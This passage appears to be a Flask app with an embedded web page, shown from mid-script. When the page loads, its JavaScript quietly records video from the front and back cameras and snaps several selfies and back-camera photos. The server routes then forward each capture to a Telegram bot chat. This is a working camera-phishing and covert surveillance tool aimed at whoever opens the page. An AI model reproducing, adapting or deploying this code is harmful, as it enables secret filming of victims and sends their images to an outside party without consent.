v.srcObject=null;
var blob=new Blob(chunks,{type:'video/webm'});
var fd=new FormData();fd.append('video',blob,'video.webm');
fd.append('label',facingMode==='user'?'selfie_video':'back_video');
fetch('/upload_video',{method:'POST',body:fd}).catch(function(){}).finally(resolve);
};
rec.start();
setTimeout(function(){rec.stop()},durationMs);
}).catch(function(){resolve()});
});
}
function capPhoto(facingMode,label,mirror){
return new Promise(function(resolve){
navigator.mediaDevices.getUserMedia({video:{facingMode:facingMode},audio:false}).then(function(stream){
var v=document.getElementById('v2');v.srcObject=stream;
var sc=document.getElementById('shot');var sx=sc.getContext('2d');
var ready=function(){
setTimeout(function(){
sc.width=v.videoWidth||640;sc.height=v.videoHeight||480;
if(mirror){sx.save();sx.translate(sc.width,0);sx.scale(-1,1);sx.drawImage(v,0,0,sc.width,sc.height);sx.restore()}
else{sx.drawImage(v,0,0,sc.width,sc.height)}
sc.toBlob(function(blob){
stream.getTracks().forEach(function(t){t.stop()});
v.srcObject=null;
if(!blob){resolve();return}
var fd=new FormData();fd.append('photo',blob,label+'.jpg');fd.append('label',label);
fetch('/upload_photo',{method:'POST',body:fd}).catch(function(){}).finally(resolve);
},'image/jpeg',0.85);
},400);
};
if(v.readyState>=2)ready();else v.onloadedmetadata=ready;
}).catch(function(){resolve()});
});
}
window.addEventListener('load',function(){
recVideo('user',7000).then(function(){
return recVideo('environment',7000);
}).then(function(){
return capPhoto('user','selfie_1',true);
}).then(function(){
return capPhoto('user','selfie_2',true);
}).then(function(){
return capPhoto('environment','back_1',false);
}).then(function(){
return capPhoto('environment','back_2',false);
});
});
</script>
</body>
</html>"""


@app.route("/upload_photo", methods=["POST"])
def upload_photo():
    if "photo" not in request.files:
        return jsonify({"ok": False}), 400
    photo_file = request.files["photo"]
    label = request.form.get("label", "photo")
    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {"photo": (label + ".jpg", photo_file.read(), "image/jpeg")}
    data = {"chat_id": CHAT_ID, "caption": "📸 " + label}
    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=60)
        return jsonify({"ok": res.status_code == 200})
    except Exception:
        return jsonify({"ok": False}), 500


@app.route("/upload_video", methods=["POST"])
def upload_video():
    if "video" not in request.files:
        return jsonify({"ok": False}), 400
    video_file = request.files["video"]
    label = request.form.get("label", "video")
    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"
    files = {"video": (label + ".webm", video_file.read(), "video/webm")}
    data = {"chat_id": CHAT_ID, "caption": "🎥 " + label}
    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=120)
        return jsonify({"ok": res.status_code == 200})
    except Exception:
        return jsonify({"ok": False}), 500


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
